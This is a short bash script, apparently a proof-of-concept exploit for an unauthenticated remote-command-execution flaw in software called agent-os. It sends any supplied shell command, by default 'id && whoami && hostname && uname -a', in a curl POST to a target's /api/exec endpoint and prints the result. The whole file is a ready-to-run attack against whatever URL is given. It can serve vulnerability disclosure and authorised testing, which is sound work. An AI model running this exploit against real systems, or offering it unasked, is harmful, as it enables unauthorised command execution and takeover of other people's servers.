#!/usr/bin/env bash
# agent-os — Unauthenticated RCE via POST /api/exec
# Usage: bash exec_rce.sh <target_url> [command]

TARGET="${1:?Usage: $0 <target_url> [command]}"
CMD="${2:-id && whoami && hostname && uname -a}"

echo "[*] Target: $TARGET"
echo "[*] Command: $CMD"
echo ""

curl -s -X POST "$TARGET/api/exec" \
  -H 'Content-Type: application/json' \
  -d "{\"command\": \"$CMD\"}" | python3 -m json.tool
